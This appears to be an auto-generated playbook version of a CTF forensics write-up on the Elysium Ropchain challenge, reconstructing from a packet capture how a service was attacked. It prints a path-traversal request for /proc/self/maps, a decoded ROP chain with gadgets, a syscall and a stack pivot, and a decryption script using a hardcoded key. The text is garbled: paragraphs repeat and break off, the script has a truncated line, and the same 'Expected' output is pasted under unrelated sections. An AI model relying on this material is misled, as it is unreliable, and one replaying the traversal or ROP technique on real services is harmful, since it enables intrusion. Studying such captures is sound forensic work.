# Insomni'hack CTF 2015: Elysium Ropchain

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-2CD682864FB25861`
> Repository: ctfs/write-ups-2015
> Original path: insomni-hack-ctf-2015/forensic/elysium-ropchain/README.md
> Source: https://github.com/ctfs/write-ups-2015/blob/172d7cf5cfc238804e127e299868365bec1c19ee/insomni-hack-ctf-2015/forensic/elysium-ropchain/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: forensics

**Category:** `forensics`
**Subcategory:** `network_forensics`
**Platform:** Insomni Hack CTF 2015
**Difficulty:** 

## Description

by 0xf4b We’re given a TAR.GZ archive containing the following files: The goal is to study the PCAP file to understand how the elysium binary has been exploited.

## Concept

by 0xf4b We’re given a TAR.GZ archive containing the following files: The goal is to study the PCAP file to understand how the elysium binary has been exploited.

## Objective

Reproduce the documented solution for Insomni'hack CTF 2015: Elysium Ropchain and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Write-up
- Studying the elysium binary
- Studying the elysium binary (command 2)
- Decryption

## Tools

python, file, wireshark, pycryptodome

## Phases

### analysis: Write-up

by 0xf4b We’re given a TAR.GZ archive containing the following files: The goal is to study the PCAP file to understand how the elysium binary has been exploited.

```bash
tar tvfz elysium_ropchain_analysis.tar.gz
drwxr-xr-x agix/agix         0 2015-02-17 17:51 forensic/
-rwxr-xr-x agix/agix   1758972 2014-11-18 14:25 forensic/libc.so.6
-rwxr-xr-x agix/agix     22427 2015-02-17 17:39 forensic/elysium
-rw-rw-r-- agix/agix     26868 2015-02-17 17:51 forensic/elysium_ropchain_analysis.pcap
```

### analysis: Studying the elysium binary

The elysium binary listens on a port passed as a parameter, and calls the handle_client() function for each new connection. This function first generates a random number of different kinds of units, then generates 16 random bytes, sends them to the client, winitializes AES cipher and sends a welcome message: The AES generation uses the 16 random bytes as an IV, and a fixed key "Elysium_Military": We can then notice that all the communications between the binary and connected clients are ciphered

Documented artifact:
.text:00001EBB loc_1EBB:                               ; CODE XREF: handle_client+77
.text:00001EBB                 mov     dword ptr [esp], 0 ; timer
.text:00001EC2                 call    _time
.text:00001EC7                 mov     [esp], eax      ; seed
.text:00001ECA                 call    _srand
.text:00001ECF                 call    generate_units
.text:00001ED4                 mov     dword ptr [esp+4], 10h
.text:00001EDC                 lea     eax, [ebp+buf]
.text:00001EE2                 mov     [esp], eax
.text:00001EE5                 call    _RAND_pseudo_bytes
.text:00001EEA                 mov     dword ptr [esp+0Ch], 0 ; flags
.text:00001EF2                 mov     dword ptr [esp+8], 10h ; n
.text:00001EFA                 lea     eax, [ebp+buf]
.text:00001F00                 mov     [esp+4], eax    ; buf
.text:00001F04                 mov     eax, [ebp+socket_fd]
.text:00001F07                 mov     [esp], eax      ; fd
.text:00001F0A

**Expected:** | Size 4B | Encrypted data |

### analysis: Studying the elysium binary (command 2)

The elysium binary listens on a port passed as a parameter, and calls the handle_client() function for each new connection. This function first generates a random number of different kinds of units, then generates 16 random bytes, sends them to the client, winitializes AES cipher and sends a welcome message: The AES generation uses the 16 random bytes as an IV, and a fixed key "Elysium_Military": We can then notice that all the communications between the binary and connected clients are ciphered

Documented artifact:
.text:00001136                 mov     [ebp+key], 'sylE'
.text:0000113D                 mov     [ebp+var_14], '_mui'
.text:00001144                 mov     [ebp+var_10], 'iliM'
.text:0000114B                 mov     [ebp+var_C], 'yrat'
.text:00001152                 mov     eax, [ebp+arg_4]
.text:00001155                 mov     [esp], eax
.text:00001158                 call    _EVP_CIPHER_CTX_init

**Expected:** | Size 4B | Encrypted data |

### exploitation: Decryption

Here is the dirty script used for decryption: The output seems concluding:

```text
#!/usr/bin/python

from scapy.all import *
import struct
from Crypto.Cipher import AES

key="Elysium_Military"
datasz=0
a=rdpcap("elysium.pcap")
randbits=""
chunk=""
for pkt in a:
    if pkt.haslayer('Raw'):
        if randbits=="":
            randbits=str(pkt['Raw'])
            aesCiph = AES.new(key, AES.MODE_CBC, randbits)
        else:
            data=str(pkt['Raw'])
            while len(data)>0:
                if datasz == 0:
                    datasz = struct.unpack(" 4:
                    chunk += data[:datasz]
                    if len(chunk) == saved_datasz:
                        print "====== FROM",pkt['IP'].src,"======"
                        aesCiph = AES.new(key, AES.MODE_CBC, randbits)
                        chunkok = aesCiph.decrypt(chunk)
                        print chunkok
                        chunk = ""
                        data = data[datasz:]
                        datasz = 0
                    else:
                        datasz = datasz - len(chunk)
                        data = ""
```

**Expected:** ====== FROM {target_ip} ======
Armadyne robots controller
====== FROM {target_ip} ======
1) Get informations 
2) List units
3) Add medical units 
4) Add military units 
5) Add social units 
6) Add spy units 
7) Add shields units 
8) Add communication units 
9) Add transport units 
a) Add computer units 
*) Exit
====== FROM {target_ip} ======
21ed4c7af50d987589a9029fc0422151be3a0fc2:2
====== FROM {target_ip} ======
Total units : 4658
Medical units : 900
Military units : 220
Social units : 249
Spy units : 91
Shield units : 646
Communication units : 921
Transport units : 807
Computer units : 824
Available units : 3534
====== FROM {target_ip} ======
1) Get informations 
2) List units
3) Add medical units 
4) Add military units 
5) Add social units 
6) Add spy units 
7) Add shields units 
8) Add communication units 
9) Add transport units 
a) Add computer units 
*) E

### analysis: Traffic study

Let's explain a bit the traffic: when data is received by the binary, it is splitted according to a ':' character using sscanf(): First part is a SHA1 hash, which should correspond to the SHA1 of the second part, which is a command number. There is also an obvious buffer overflow allowing to overwrite past a stack buffer (#VULN1). Looking at the decrypted traffic, we first notice the exploitation of a second vulnerability (VULN#2) in the "Get Informations" command handler (number 1). This is a p

Documented artifact:
.text:000017D1                 mov     eax, [ebp+cmd]
.text:000017D4                 mov     [esp+0Ch], eax
.text:000017D8                 lea     eax, [ebp+sha1_recvd]
.text:000017DB                 mov     [esp+8], eax
.text:000017DF                 lea     eax, (asc_27DE - 4000h)[ebx] ; "%[^:]:%[^\n]"
.text:000017E5                 mov     [esp+4], eax    ; format
.text:000017E9                 mov     eax, [ebp+s]
.text:000017EC                 mov     [esp], eax      ; s
.text:000017EF                 call    _sscanf

### analysis: Traffic study (command 2)

Let's explain a bit the traffic: when data is received by the binary, it is splitted according to a ':' character using sscanf(): First part is a SHA1 hash, which should correspond to the SHA1 of the second part, which is a command number. There is also an obvious buffer overflow allowing to overwrite past a stack buffer (#VULN1). Looking at the decrypted traffic, we first notice the exploitation of a second vulnerability (VULN#2) in the "Get Informations" command handler (number 1). This is a p

Documented artifact:
====== FROM {target_ip} ======
ad627891fd066f3a7c9b613b99c5c0f9c473e7f9:1 ../../../../../../../../proc/self/maps
====== FROM {target_ip} ======
b7422000-b7424000 rw-p 00000000 00:00 0 
b7424000-b7427000 r-xp 00000000 ca:01 132831     /lib/i386-linux-gnu/libdl-2.19.so
b7427000-b7428000 r--p 00002000 ca:01 132831     /lib/i386-linux-gnu/libdl-2.19.so
b7428000-b7429000 rw-p 00003000 ca:01 132831     /lib/i386-linux-gnu/libdl-2.19.so
b7429000-b75d2000 r-xp 00000000 ca:01 132822     /lib/i386-linux-gnu/libc-2.19.so
b75d2000-b75d3000 ---p 001a9000 ca:01 132822     /lib/i386-linux-gnu/libc-2.19.so
b75d3000-b75d5000 r--p 001a9000 ca:01 132822     /lib/i386-linux-gnu/libc-2.19.so
b75d5000-b75d6000 rw-p 001ab000 ca:01 132822     /lib/i386-linux-gnu/libc-2.19.so
b75d6000-b75d9000 rw-p 00000000 00:00 0 
b75d9000-b776c000 r-xp 00000000 ca:01 147354     /lib/i386-linux-gnu/libcrypto.so.1.0.0
b776c000-b777b000 r--p 00193000 ca:01 147354     /lib/i386-linux-gnu/libcrypto.so.1.0.

### analysis: Traffic study (command 3)

Let's explain a bit the traffic: when data is received by the binary, it is splitted according to a ':' character using sscanf(): First part is a SHA1 hash, which should correspond to the SHA1 of the second part, which is a command number. There is also an obvious buffer overflow allowing to overwrite past a stack buffer (#VULN1). Looking at the decrypted traffic, we first notice the exploitation of a second vulnerability (VULN#2) in the "Get Informations" command handler (number 1). This is a p

Documented artifact:
.data:00004100 units           dd 900
.data:00004104 dword_4104      dd 220
.data:00004108 dword_4108      dd 249
.data:0000410C dword_410C      dd 91
.data:00004110 dword_4110      dd 646
.data:00004114 dword_4114      dd 921
.data:00004118 dword_4118      dd 807
.data:0000411C dword_411C      dd 824

### analysis: ROP Chain

The libc.so.6 and the elysium binary being provided, we can resolve each address of the ROP chain. Once an address has been resolved, it is added to a dictionary, and a Python script shows us a "pretty" rop chain: The output is (comments have been added for better comprehension): This ROP chain reads 0x124 bytes on the socket and stores them @0xb77b6420. Then the stack is shifted to point to 0xb77b6420. We thus understand that a second ROP chain has been sent to the server. We can retrieve these

```text
#!/usr/bin/python

import struct

resolved = {
    0xb75735da: "pop esi ; pop edi ; pop ebp ; ret",
    0xb7519051: "pop ecx ; pop eax; ret",
    0xb7564788: "sub eax,ecx ; ret",
    0xb7513728: "xchg ebx,eax ; ret",
    0xb7545599: "mov edx,eax ; mov eax,edx ; ret",
    0xb75153a1: "int 0x80 ; pop ebp ; pop edi ; pop esi ; pop ebx ; ret",
    0xb75ccbdd: "pop esp ; ret",
}

rop_chain = "da3557b76335416330617bb741633841519051b76063626164636261884756b7283751b7519051b74062626164636261884756b7995554b7519051b720647bb723647bb7884756b7a15351b761676978736372746f73656666757575ddcb5cb720647bb7".decode("hex")

while len(rop_chain)>4:
    value = struct.unpack("<L",rop_chain[:4])[0]
    comment = ""
    if value in resolved:
        comment = resolved[value]
    print hex(value) + "\t" + comment
    rop_chain = rop_chain[4:]
```

**Expected:** 0xb7516eb0      setsockopt()
0xb74622f7      add esp,0x1c ; ret
0x4     
0x0     
0x2     
0x13370100      
0x1     
0x78696761      
0x78696761      
0xb7516d30      send()
0xb74622f7      add esp,0x1c ; ret
0x4     
0xb77b2000      
0x100   
0x0     
0x78696761      
0x78696761      
0x78696761      
0xb74ded90      sleep()
0xb7519051      pop ecx ; pop eax; ret
0x1     
0x78696761      
0xb7516eb0      setsockopt()
0xb74622f7      add esp,0x1c ; ret
0x4     
0x0     
0x2     
0x13370101      
0x1     
0x78696761      
0x78696761      
0xb7516d30      send()
0xb74622f7      add esp,0x1c ; ret
0x4     
0xb77b213b      
0xc5    
0x0     
0x78696761      
0x78696761      
0x78696761      
0xb74ded90      sleep()
0xb7519051      pop ecx ; pop eax; ret
0x1     
0x78696761      
0xb7516eb0      setsockopt()
0xb74622f7      add esp,0x1c ; ret
0x4     
0x0     
0x2     
0x13370102      
0x1     
0x78696761      
0x78696761      
0xb7516d30      send()
0xb74622f7      add esp,0x1c ; ret
0x4

### analysis: ROP Chain (command 2)

The libc.so.6 and the elysium binary being provided, we can resolve each address of the ROP chain. Once an address has been resolved, it is added to a dictionary, and a Python script shows us a "pretty" rop chain: The output is (comments have been added for better comprehension): This ROP chain reads 0x124 bytes on the socket and stores them @0xb77b6420. Then the stack is shifted to point to 0xb77b6420. We thus understand that a second ROP chain has been sent to the server. We can retrieve these

```bash
python elrop.py
0xb75735da	pop esi ; pop edi ; pop ebp ; ret
0x63413563
0xb77b6130
0x41386341
0xb7519051	pop ecx ; pop eax; ret
0x61626360
0x61626364
0xb7564788	sub eax,ecx ; ret			# EAX = 4
0xb7513728	xchg ebx,eax ; ret			# EBX = 4
0xb7519051	pop ecx ; pop eax; ret
0x61626240
0x61626364
0xb7564788	sub eax,ecx ; ret			# EAX = 0x124
0xb7545599	mov edx,eax ; mov eax,edx ; ret		# EDX = 0x124
0xb7519051	pop ecx ; pop eax; ret
0xb77b6420
0xb77b6423
0xb7564788	sub eax,ecx ; ret			# EAX = 0x3 ; ECX = 0xb77b6420
0xb75153a1	int 0x80 ; pop ; pop ; pop ; pop ; ret	# SYSCALL => read(4, 0xb77b6420, 0x124)
0x78696761
0x74726373
0x6665736f
0x75757566
0xb75ccbdd	pop esp ; ret				# ESP = 0xb77b6420
0xb77b6420
```

**Expected:** 0xb7516eb0      setsockopt()
0xb74622f7      add esp,0x1c ; ret
0x4     
0x0     
0x2     
0x13370100      
0x1     
0x78696761      
0x78696761      
0xb7516d30      send()
0xb74622f7      add esp,0x1c ; ret
0x4     
0xb77b2000      
0x100   
0x0     
0x78696761      
0x78696761      
0x78696761      
0xb74ded90      sleep()
0xb7519051      pop ecx ; pop eax; ret
0x1     
0x78696761      
0xb7516eb0      setsockopt()
0xb74622f7      add esp,0x1c ; ret
0x4     
0x0     
0x2     
0x13370101      
0x1     
0x78696761      
0x78696761      
0xb7516d30      send()
0xb74622f7      add esp,0x1c ; ret
0x4     
0xb77b213b      
0xc5    
0x0     
0x78696761      
0x78696761      
0x78696761      
0xb74ded90      sleep()
0xb7519051      pop ecx ; pop eax; ret
0x1     
0x78696761      
0xb7516eb0      setsockopt()
0xb74622f7      add esp,0x1c ; ret
0x4     
0x0     
0x2     
0x13370102      
0x1     
0x78696761      
0x78696761      
0xb7516d30      send()
0xb74622f7      add esp,0x1c ; ret
0x4

### analysis: ROP Chain (command 3)

The libc.so.6 and the elysium binary being provided, we can resolve each address of the ROP chain. Once an address has been resolved, it is added to a dictionary, and a Python script shows us a "pretty" rop chain: The output is (comments have been added for better comprehension): This ROP chain reads 0x124 bytes on the socket and stores them @0xb77b6420. Then the stack is shifted to point to 0xb77b6420. We thus understand that a second ROP chain has been sent to the server. We can retrieve these

```bash
python elrop.py
0xb74a7b90	memfrob()
0xb7519051	pop ecx ; pop eax; ret
0xb77b6430
0x114
0x9d7b22aa
0x9d6c08dd
0x391d2a2a
0x2a2a0a2a
[...]
```

**Expected:** 0xb7516eb0      setsockopt()
0xb74622f7      add esp,0x1c ; ret
0x4     
0x0     
0x2     
0x13370100      
0x1     
0x78696761      
0x78696761      
0xb7516d30      send()
0xb74622f7      add esp,0x1c ; ret
0x4     
0xb77b2000      
0x100   
0x0     
0x78696761      
0x78696761      
0x78696761      
0xb74ded90      sleep()
0xb7519051      pop ecx ; pop eax; ret
0x1     
0x78696761      
0xb7516eb0      setsockopt()
0xb74622f7      add esp,0x1c ; ret
0x4     
0x0     
0x2     
0x13370101      
0x1     
0x78696761      
0x78696761      
0xb7516d30      send()
0xb74622f7      add esp,0x1c ; ret
0x4     
0xb77b213b      
0xc5    
0x0     
0x78696761      
0x78696761      
0x78696761      
0xb74ded90      sleep()
0xb7519051      pop ecx ; pop eax; ret
0x1     
0x78696761      
0xb7516eb0      setsockopt()
0xb74622f7      add esp,0x1c ; ret
0x4     
0x0     
0x2     
0x13370102      
0x1     
0x78696761      
0x78696761      
0xb7516d30      send()
0xb74622f7      add esp,0x1c ; ret
0x4

## Source

- Repository: `ctfs/write-ups-2015`
- Path: `insomni-hack-ctf-2015/forensic/elysium-ropchain/README.md`
- Commit: `172d7cf5cfc238804e127e299868365bec1c19ee`
- URL: https://github.com/ctfs/write-ups-2015/blob/172d7cf5cfc238804e127e299868365bec1c19ee/insomni-hack-ctf-2015/forensic/elysium-ropchain/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
